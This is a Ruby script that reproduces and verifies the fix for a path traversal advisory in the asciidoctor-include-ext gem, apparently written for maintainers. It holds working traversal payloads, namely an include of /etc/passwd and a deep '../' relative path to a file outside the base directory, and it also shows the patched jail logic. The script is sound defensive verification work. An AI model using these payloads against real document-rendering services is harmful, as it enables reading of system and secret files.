#!/usr/bin/env ruby
# frozen_string_literal: true
#
# Reproduction & verification for GHSA-v222-6mr4-qj29
# Path Traversal in asciidoctor-include-ext (IncludeProcessor#resolve_target_path)
#
# VULNERABILITY (now fixed):
#   In lib/asciidoctor/include_ext/include_processor.rb, resolve_target_path
#   previously called:
#     reader.document.normalize_system_path(target, reader.dir, nil, ...)
#                                                                ^^^
#   The third argument (jail) was nil. When Asciidoctor runs in UNSAFE mode
#   (the default for CLI and most programmatic usage), nil jail means NO
#   directory restriction. An include directive with path traversal sequences
#   or absolute paths could read ANY file on the filesystem.
#
# FIX:
#   Pass reader.document.base_dir as the jail parameter so paths are
#   constrained to the document's base directory.
#
# HOW TO RUN:
#   bundle exec ruby repro_path_traversal.rb
#
# EXPECTED OUTPUT (after fix):
#   Tests 1 and 2 show [NOT VULNERABLE] - traversal is now blocked.
#   Test 3 shows [FIXED] confirming the jail enforcement.

require 'fileutils'
require 'tmpdir'
require 'asciidoctor/include_ext/include_processor'

puts "=" * 70
puts "GHSA-v222-6mr4-qj29: Path Traversal in asciidoctor-include-ext"
puts "=" * 70
puts
puts "Asciidoctor version: #{Asciidoctor::VERSION}"
puts "Extension: asciidoctor-include-ext #{Asciidoctor::IncludeExt::VERSION}"
puts

# --- Test 1: Absolute path traversal in UNSAFE mode ---
puts "-" * 70
puts "TEST 1: Absolute path include in UNSAFE mode (default for CLI)"
puts "-" * 70

processor = Asciidoctor::IncludeExt::IncludeProcessor.new
output = Asciidoctor.convert(
  "include::/etc/passwd[]",
  safe: :unsafe,
  header_footer: false,
  base_dir: '/tmp',
  extensions: proc { include_processor processor }
)

if output.include?('root:')
  puts "[VULNERABLE] include::/etc/passwd[] succeeded!"
  puts "  First line of output: #{output.lines.first.strip}"
  test1_pass = true
else
  puts "[NOT VULNERABLE] /etc/passwd was not included."
  test1_pass = false
end
puts

# --- Test 2: Relative path traversal in UNSAFE mode ---
puts "-" * 70
puts "TEST 2: Relative path traversal in UNSAFE mode"
puts "-" * 70

base_dir = Dir.mktmpdir('asciidoc_jail')
secret_dir = Dir.mktmpdir('asciidoc_secret')
secret_file = File.join(secret_dir, 'secret.txt')
File.write(secret_file, "TOP_SECRET_DATA_EXFILTRATED")

# Build relative traversal from base_dir to secret_file
relative_path = "../../../../../../../../..#{secret_file}"

processor2 = Asciidoctor::IncludeExt::IncludeProcessor.new
output2 = Asciidoctor.convert(
  "include::#{relative_path}[]",
  safe: :unsafe,
  header_footer: false,
  base_dir: base_dir,
  extensions: proc { include_processor processor2 }
)

if output2.include?('TOP_SECRET_DATA_EXFILTRATED')
  puts "[VULNERABLE] Relative path traversal escaped base_dir!"
  puts "  base_dir: #{base_dir}"
  puts "  target:   #{secret_file} (outside base_dir)"
  puts "  payload:  include::#{relative_path}[]"
  test2_pass = true
else
  puts "[NOT VULNERABLE] Relative traversal was blocked."
  test2_pass = false
end
puts

# --- Test 3: Demonstrate the fix (what SHOULD happen) ---
puts "-" * 70
puts "TEST 3: Demonstrating the fix - passing base_dir as jail"
puts "-" * 70

# Monkey-patch to show what the fix looks like
module FixedResolve
  def resolve_target_path(target, reader)
    return target if target_http? target
    # FIX: Pass reader.document.base_dir as jail instead of nil
    path = reader.document.normalize_system_path(
      target, reader.dir, reader.document.base_dir,
      target_name: 'include file'
    )
    path if ::File.file?(path)
  end
end

fixed_processor = Asciidoctor::IncludeExt::IncludeProcessor.new
fixed_processor.extend(FixedResolve)

output3 = Asciidoctor.convert(
  "include::/etc/passwd[]",
  safe: :unsafe,
  header_footer: false,
  base_dir: '/tmp',
  extensions: proc { include_processor fixed_processor }
)

if output3.include?('root:')
  puts "[STILL VULNERABLE] Fix did not work."
  test3_pass = false
else
  puts "[FIXED] With base_dir as jail, /etc/passwd is blocked."
  puts "  Output: #{output3.lines.first&.strip}"
  test3_pass = true
end
puts

# --- Summary ---
puts "=" * 70
puts "SUMMARY"
puts "=" * 70
puts
puts "Root cause: lib/asciidoctor/include_ext/include_processor.rb:102"
puts "  normalize_system_path(target, reader.dir, nil, ...)"
puts "                                              ^^^"
puts "  nil jail = no path boundary enforcement in UNSAFE mode"
puts
puts "Impact: Any user-controlled include:: directive can read arbitrary"
puts "  files when Asciidoctor is configured in UNSAFE mode (the default"
puts "  for CLI usage and common in programmatic usage)."
puts
puts "Fix: Pass reader.document.base_dir (or a configured jail) as the"
puts "  third argument instead of nil."
puts
puts "Test 1 (absolute path):      #{test1_pass ? 'VULNERABLE' : 'not vulnerable'}"
puts "Test 2 (relative traversal): #{test2_pass ? 'VULNERABLE' : 'not vulnerable'}"
puts "Test 3 (with fix applied):   #{test3_pass ? 'FIXED' : 'still vulnerable'}"

FileUtils.rm_rf(base_dir)
FileUtils.rm_rf(secret_dir)

# After the fix: tests 1 & 2 should show NOT vulnerable, test 3 should show FIXED
exit(!test1_pass && !test2_pass && test3_pass ? 0 : 1)
